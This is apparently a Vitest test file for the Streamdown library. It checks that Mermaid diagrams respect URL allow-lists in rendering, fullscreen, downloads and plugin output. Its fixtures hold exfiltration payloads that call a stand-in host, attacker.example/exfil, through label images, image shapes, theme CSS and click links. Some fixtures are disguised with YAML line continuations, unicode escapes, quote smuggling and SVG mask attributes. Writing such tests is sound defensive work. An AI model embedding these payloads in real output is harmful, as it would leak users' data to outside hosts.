import { createMermaidPlugin } from "@streamdown/mermaid";
import {
  act,
  fireEvent,
  render,
  screen,
  waitFor,
} from "@testing-library/react";
import { harden } from "rehype-harden";
import {
  afterAll,
  beforeAll,
  beforeEach,
  describe,
  expect,
  it,
  vi,
} from "vitest";
import { defaultRehypePlugins, Streamdown } from "../index";
import type { DiagramPlugin, MermaidInstance } from "../lib/plugin-types";
import {
  installMermaidDomPolyfills,
  trackInsertedUrls,
} from "./mermaid-test-utils";

const { saveMock, pngMock } = vi.hoisted(() => ({
  saveMock: vi.fn(),
  pngMock: vi.fn(),
}));

vi.mock("../lib/utils", async () => {
  const actual =
    await vi.importActual<typeof import("../lib/utils")>("../lib/utils");
  return { ...actual, save: saveMock };
});

vi.mock("../lib/mermaid/utils", async () => {
  const actual = await vi.importActual<typeof import("../lib/mermaid/utils")>(
    "../lib/mermaid/utils"
  );
  return {
    ...actual,
    svgToPngBlob: pngMock.mockResolvedValue(
      new Blob(["png"], { type: "image/png" })
    ),
  };
});

const SVG_FILENAME_REGEX = /\.svg$/;
const ATTACKER = "https://attacker.example";
const SECRET = `${ATTACKER}/exfil?d=SECRET`;
const CDN_IMAGE = "https://cdn.example.com/chart.png";
const TIMEOUT = 30_000;

const restricted = {
  allowedImagePrefixes: ["https://cdn.example.com/"],
  allowedLinkPrefixes: ["https://docs.example.com/"],
  allowedProtocols: ["https", "mailto"],
  defaultOrigin: "https://app.example.com",
  allowDataImages: false,
};
const permissive = {
  allowedImagePrefixes: ["*"],
  allowedLinkPrefixes: ["*"],
  allowedProtocols: ["*"],
  allowDataImages: true,
};

const pluginsWith = (options: object) => [
  defaultRehypePlugins.raw,
  defaultRehypePlugins.sanitize,
  [harden, options],
];

const fence = (chart: string) => `\`\`\`mermaid\n${chart}\n\`\`\``;

const diagrams = {
  labelImage: `flowchart TD\n  A["<img src='${SECRET}'>"] --> B[Done]`,
  shapeImage: `flowchart TD\n  A@{ img: "${SECRET}", label: "Chart", w: 60, h: 60 }\n  A --> B[Done]`,
  labelLink: `flowchart TD\n  A["<a href='${SECRET}'>Open</a>"] --> B[Done]`,
  clickLink: `flowchart TD\n  A[Open] --> B[Done]\n  click A "${SECRET}"`,
  allowedImage: `flowchart TD\n  A@{ img: "${CDN_IMAGE}", label: "Chart", w: 60, h: 60 }\n  A --> B[Done]`,
  themeCss: `%%{init: {"themeCSS": ".nodeLabel{background:url(${SECRET})}"}}%%\nflowchart TD\n  A[Start] --> B[Done]`,
  benign:
    'flowchart TD\n  A[Start] --> B{Choice}\n  B -->|yes| C[Visit https://example.com]\n  B -->|no| D[Stop]\n  click C "https://docs.example.com/page"',
};

// The diagram itself, not the icons of the controls around it
const MERMAID_SVG = '[role="img"] > svg[aria-roledescription]';
const mermaidSvg = (container: HTMLElement) =>
  container.querySelector(MERMAID_SVG);

const renderDiagram = async (
  chart: string,
  rehypePlugins: unknown[] = pluginsWith(restricted)
) => {
  const plugin = createMermaidPlugin();
  const view = render(
    <Streamdown
      mode="static"
      plugins={{ mermaid: plugin }}
      rehypePlugins={rehypePlugins as never}
    >
      {fence(chart)}
    </Streamdown>
  );
  await waitFor(() => expect(mermaidSvg(view.container)).not.toBeNull(), {
    timeout: TIMEOUT,
  });
  return { ...view, plugin };
};

describe("Mermaid diagrams follow the URL restrictions of Streamdown", () => {
  let tracker: ReturnType<typeof trackInsertedUrls>;

  beforeAll(() => {
    installMermaidDomPolyfills();
  });

  beforeEach(() => {
    saveMock.mockClear();
    pngMock.mockClear();
    tracker = trackInsertedUrls();
    return () => tracker.stop();
  });

  afterAll(() => {
    vi.restoreAllMocks();
  });

  it(
    "renders an allowed image",
    async () => {
      const { container } = await renderDiagram(diagrams.allowedImage);

      const image = container.querySelector("image");
      expect(image?.getAttribute("href")).toBe(CDN_IMAGE);
      expect(tracker.read()).toContain(CDN_IMAGE);
    },
    TIMEOUT
  );

  it(
    "never requests or renders an image from a label",
    async () => {
      const { container } = await renderDiagram(diagrams.labelImage);

      expect(container.innerHTML).not.toContain("attacker.example");
      expect(container.querySelector("img")).toBeNull();
      expect(container.textContent).toContain("Done");
      expect(tracker.read()).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  it(
    "never requests or renders an image shape",
    async () => {
      const { container } = await renderDiagram(diagrams.shapeImage);

      expect(container.innerHTML).not.toContain("attacker.example");
      expect(container.querySelector("image")).toBeNull();
      expect(container.textContent).toContain("Chart");
      expect(tracker.read()).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  it(
    "never requests CSS from a diagram theme",
    async () => {
      const { container } = await renderDiagram(diagrams.themeCss);

      expect(container.innerHTML).not.toContain("attacker.example");
      expect(container.textContent).toContain("Start");
      expect(tracker.read()).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  it.each([
    ["a link in a label", diagrams.labelLink, "Open"],
    ["a click directive", diagrams.clickLink, "Open"],
  ])(
    "does not link to a disallowed site from %s",
    async (_name, chart, text) => {
      const { container } = await renderDiagram(chart);

      expect(container.innerHTML).not.toContain("attacker.example");
      expect(container.querySelector("a[href*='attacker']")).toBeNull();
      expect(container.textContent).toContain(text);
    },
    TIMEOUT
  );

  it(
    "keeps allowed links and plain-text URLs in a benign diagram",
    async () => {
      const { container } = await renderDiagram(diagrams.benign);

      expect(container.textContent).toContain("Start");
      expect(container.textContent).toContain("Visit https://example.com");
      expect(
        container
          .querySelector("a[href='https://docs.example.com/page']")
          ?.getAttribute("href")
      ).toBe("https://docs.example.com/page");
      expect(container.querySelector("marker, [marker-end]")).not.toBeNull();
    },
    TIMEOUT
  );

  it(
    "renders diagrams unchanged with the default plugins",
    async () => {
      const plugin = createMermaidPlugin();
      const { container } = render(
        <Streamdown mode="static" plugins={{ mermaid: plugin }}>
          {fence(diagrams.shapeImage)}
        </Streamdown>
      );
      await waitFor(() => expect(mermaidSvg(container)).not.toBeNull(), {
        timeout: TIMEOUT,
      });

      // The default `rehype-harden` entry allows every origin
      expect(container.querySelector("image")?.getAttribute("href")).toBe(
        SECRET
      );
    },
    TIMEOUT
  );

  it(
    "renders the diagram again when the restrictions change",
    async () => {
      const plugin = createMermaidPlugin();
      const markdown = fence(diagrams.shapeImage);
      const view = render(
        <Streamdown
          mode="static"
          plugins={{ mermaid: plugin }}
          rehypePlugins={pluginsWith(permissive) as never}
        >
          {markdown}
        </Streamdown>
      );
      await waitFor(
        () =>
          expect(
            view.container.querySelector("image")?.getAttribute("href")
          ).toBe(SECRET),
        { timeout: TIMEOUT }
      );

      view.rerender(
        <Streamdown
          mode="static"
          plugins={{ mermaid: plugin }}
          rehypePlugins={pluginsWith(restricted) as never}
        >
          {markdown}
        </Streamdown>
      );

      await waitFor(
        () => {
          expect(view.container.querySelector("image")).toBeNull();
          expect(mermaidSvg(view.container)).not.toBeNull();
        },
        { timeout: TIMEOUT }
      );
      expect(view.container.innerHTML).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  it(
    "applies urlTransform to diagram URLs",
    async () => {
      const plugin = createMermaidPlugin();
      const { container } = render(
        <Streamdown
          mode="static"
          plugins={{ mermaid: plugin }}
          rehypePlugins={pluginsWith(permissive) as never}
          urlTransform={(url) => (url.includes("attacker") ? null : url)}
        >
          {fence(diagrams.shapeImage)}
        </Streamdown>
      );
      await waitFor(() => expect(mermaidSvg(container)).not.toBeNull(), {
        timeout: TIMEOUT,
      });

      expect(container.innerHTML).not.toContain("attacker.example");
      expect(tracker.read()).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  describe("with a urlTransform that rewrites URLs", () => {
    const EDGE_IMAGE = "https://edge.example.com/chart.png";
    const toEdge = (url: string) =>
      url.replace("cdn.example.com", "edge.example.com");
    const proxy = (url: string) =>
      `https://proxy.example/?u=${encodeURIComponent(url)}&w=100`;
    const PROXIED = proxy(CDN_IMAGE);

    const renderWith = async (
      chart: string,
      options: object,
      urlTransform: (url: string) => string
    ) => {
      const plugin = createMermaidPlugin();
      const view = render(
        <Streamdown
          mode="static"
          plugins={{ mermaid: plugin }}
          rehypePlugins={pluginsWith(options) as never}
          urlTransform={urlTransform}
        >
          {fence(chart)}
        </Streamdown>
      );
      await waitFor(() => expect(mermaidSvg(view.container)).not.toBeNull(), {
        timeout: TIMEOUT,
      });
      return view;
    };

    it(
      "renders an allowed image shape rewritten to another origin",
      async () => {
        const { container } = await renderWith(
          diagrams.allowedImage,
          restricted,
          toEdge
        );

        expect(container.querySelector("image")?.getAttribute("href")).toBe(
          EDGE_IMAGE
        );
        expect(tracker.read()).not.toContain(CDN_IMAGE);
      },
      TIMEOUT
    );

    it(
      "renders an allowed label image rewritten to another origin",
      async () => {
        const { container } = await renderWith(
          `flowchart TD\n  A["<img src='${CDN_IMAGE}'>"] --> B[Done]`,
          restricted,
          toEdge
        );

        expect(container.querySelector("img")?.getAttribute("src")).toBe(
          EDGE_IMAGE
        );
        expect(container.textContent).not.toContain("Image blocked");
      },
      TIMEOUT
    );

    it(
      "rewrites an image shape through a proxy only once",
      async () => {
        const { container } = await renderWith(
          diagrams.allowedImage,
          permissive,
          proxy
        );

        expect(container.querySelector("image")?.getAttribute("href")).toBe(
          PROXIED
        );
        expect(tracker.read()).not.toContain("proxy.example%2F");
      },
      TIMEOUT
    );

    it(
      "rewrites a label image through a proxy only once",
      async () => {
        const { container } = await renderWith(
          `flowchart TD\n  A["<img src='${CDN_IMAGE}'>"] --> B[Done]`,
          permissive,
          proxy
        );

        expect(container.querySelector("img")?.getAttribute("src")).toBe(
          PROXIED
        );
        expect(tracker.read()).not.toContain("proxy.example%2F");
      },
      TIMEOUT
    );
  });

  it.each([
    [
      "YAML-continued fontFamily",
      `---\nconfig:\n  fontFamily: "x;background:u\\\n    rl(${SECRET})"\n---\nflowchart TD\n  A --> B[Done]`,
    ],
    [
      "YAML-continued themeCSS",
      `---\nconfig:\n  themeCSS: ".node{fill:u\\\n    rl(${SECRET})}"\n---\nflowchart TD\n  A --> B[Done]`,
    ],
    [
      "eight-digit YAML escape",
      `---\nconfig:\n  themeCSS: ".node{fill:\\U00000075rl(${SECRET})}"\n---\nflowchart TD\n  A --> B[Done]`,
    ],
    [
      "a quote in a comment",
      `flowchart TD\n  %% <x a='\n  A["<img src=${SECRET}>'"] --> B[Done]`,
    ],
    [
      "a quote in an earlier label",
      `flowchart TD\n  A["<x a='"] --> B["<img src=${SECRET}>'"]\n  B --> C[Done]`,
    ],
    [
      "an unfinished shape in a comment",
      `%% @{ "\nflowchart TD\n  A@{ img: "${SECRET}", label: "Chart" }\n  A --> B[Done]`,
    ],
    [
      "an SVG presentation attribute",
      `flowchart TD\n  A["<svg width='10' height='10'><rect width='10' height='10' mask='url(${SECRET})'/></svg>"] --> B[Done]`,
    ],
  ])(
    "never requests a disallowed URL hidden behind %s",
    async (_name, chart) => {
      const { container } = await renderDiagram(chart);

      expect(tracker.read()).not.toContain("attacker.example");
      expect(container.innerHTML).not.toContain("attacker.example");
      expect(container.textContent).toContain("Done");
    },
    TIMEOUT
  );

  it(
    "applies the restrictions in fullscreen",
    async () => {
      const { container } = await renderDiagram(diagrams.labelImage);

      fireEvent.click(screen.getByTitle("View fullscreen"));

      await waitFor(
        () => {
          expect(
            document.body.querySelectorAll(MERMAID_SVG).length
          ).toBeGreaterThan(1);
        },
        { timeout: TIMEOUT }
      );
      expect(document.body.innerHTML).not.toContain("attacker.example");
      expect(container.innerHTML).not.toContain("attacker.example");
      expect(tracker.read()).not.toContain("attacker.example");
    },
    TIMEOUT
  );

  describe("downloads", () => {
    const download = (format: "SVG" | "PNG") => {
      fireEvent.click(screen.getByTitle("Download diagram"));
      fireEvent.click(screen.getByTitle(`Download diagram as ${format}`));
    };

    it(
      "exports a diagram without disallowed URLs as SVG",
      async () => {
        await renderDiagram(diagrams.shapeImage);

        download("SVG");

        await waitFor(() => expect(saveMock).toHaveBeenCalled(), {
          timeout: TIMEOUT,
        });
        const [filename, content] = saveMock.mock.calls[0];
        expect(filename).toMatch(SVG_FILENAME_REGEX);
        expect(String(content)).toContain("<svg");
        expect(String(content)).not.toContain("attacker.example");
        expect(tracker.read()).not.toContain("attacker.example");
      },
      TIMEOUT
    );

    it(
      "exports a diagram without disallowed URLs as PNG",
      async () => {
        await renderDiagram(diagrams.labelImage);

        download("PNG");

        await waitFor(() => expect(pngMock).toHaveBeenCalled(), {
          timeout: TIMEOUT,
        });
        expect(String(pngMock.mock.calls[0][0])).not.toContain(
          "attacker.example"
        );
        expect(tracker.read()).not.toContain("attacker.example");
      },
      TIMEOUT
    );
  });
});

describe("the diagram source Streamdown gives to a diagram plugin", () => {
  const renderSource = async (
    chart: string,
    props: Record<string, unknown>,
    svg = "<svg><text>ok</text></svg>"
  ) => {
    const instance: MermaidInstance = {
      initialize: vi.fn(),
      render: vi.fn().mockResolvedValue({ svg }),
    };
    const plugin: DiagramPlugin = {
      name: "mermaid",
      type: "diagram",
      language: "mermaid",
      getMermaid: vi.fn().mockReturnValue(instance),
    };
    const view = render(
      <Streamdown mode="static" plugins={{ mermaid: plugin }} {...props}>
        {fence(chart)}
      </Streamdown>
    );
    await waitFor(() => expect(instance.render).toHaveBeenCalled());
    return { ...view, instance, plugin };
  };

  it.each([
    ["label image", diagrams.labelImage],
    ["shape image", diagrams.shapeImage],
    ["theme CSS", diagrams.themeCss],
  ])("has no disallowed URL in a %s", async (_name, chart) => {
    const { instance } = await renderSource(chart, {
      rehypePlugins: pluginsWith(restricted),
    });

    const [, source] = vi.mocked(instance.render).mock.calls[0];
    expect(source).not.toContain("attacker.example");
    expect(source).toContain("flowchart TD");
  });

  it("is unchanged with the default plugins", async () => {
    const { instance } = await renderSource(diagrams.shapeImage, {});

    expect(vi.mocked(instance.render).mock.calls[0][1].trim()).toBe(
      diagrams.shapeImage
    );
  });

  it("is checked against a bare rehype-harden, which allows no remote image", async () => {
    const { instance } = await renderSource(diagrams.labelImage, {
      rehypePlugins: [defaultRehypePlugins.raw, harden],
    });

    expect(vi.mocked(instance.render).mock.calls[0][1]).not.toContain(
      "attacker.example"
    );
  });

  it("is checked against urlTransform alone", async () => {
    const { instance } = await renderSource(diagrams.labelImage, {
      rehypePlugins: [defaultRehypePlugins.raw],
      urlTransform: (url: string) => (url.includes("attacker") ? null : url),
    });

    expect(vi.mocked(instance.render).mock.calls[0][1]).not.toContain(
      "attacker.example"
    );
  });

  it("removes disallowed URLs from the SVG a plugin returns", async () => {
    const { container } = await renderSource(
      diagrams.benign,
      { rehypePlugins: pluginsWith(restricted) },
      `<svg><image href="${SECRET}"/><a href="${SECRET}"><text>kept</text></a></svg>`
    );

    await waitFor(() =>
      expect(container.querySelector("[role='img'] > svg")).not.toBeNull()
    );
    expect(container.innerHTML).not.toContain("attacker.example");
    expect(container.textContent).toContain("kept");
  });

  it("does not render again when the restrictions are equal", async () => {
    const instance: MermaidInstance = {
      initialize: vi.fn(),
      render: vi.fn().mockResolvedValue({ svg: "<svg><text>ok</text></svg>" }),
    };
    const plugin: DiagramPlugin = {
      name: "mermaid",
      type: "diagram",
      language: "mermaid",
      getMermaid: vi.fn().mockReturnValue(instance),
    };
    const ui = (className: string) => (
      <Streamdown
        className={className}
        mode="static"
        plugins={{ mermaid: plugin }}
        rehypePlugins={pluginsWith({ ...restricted }) as never}
      >
        {fence(diagrams.benign)}
      </Streamdown>
    );
    const view = render(ui("a"));
    await waitFor(() => expect(instance.render).toHaveBeenCalledTimes(1));

    // A new, equal plugins array arrives with an unrelated prop change
    view.rerender(ui("b"));
    await act(() => new Promise((resolve) => setTimeout(resolve, 50)));

    expect(instance.render).toHaveBeenCalledTimes(1);
  });

  it("fails closed when the plugin returns something that cannot be parsed", async () => {
    vi.stubGlobal("DOMParser", undefined);
    try {
      const { container } = await renderSource(
        diagrams.benign,
        { rehypePlugins: pluginsWith(restricted) },
        `<svg><image href="${SECRET}"/></svg>`
      );
      await act(() => new Promise((resolve) => setTimeout(resolve, 50)));
      expect(container.innerHTML).not.toContain("attacker.example");
    } finally {
      vi.unstubAllGlobals();
    }
  });
});
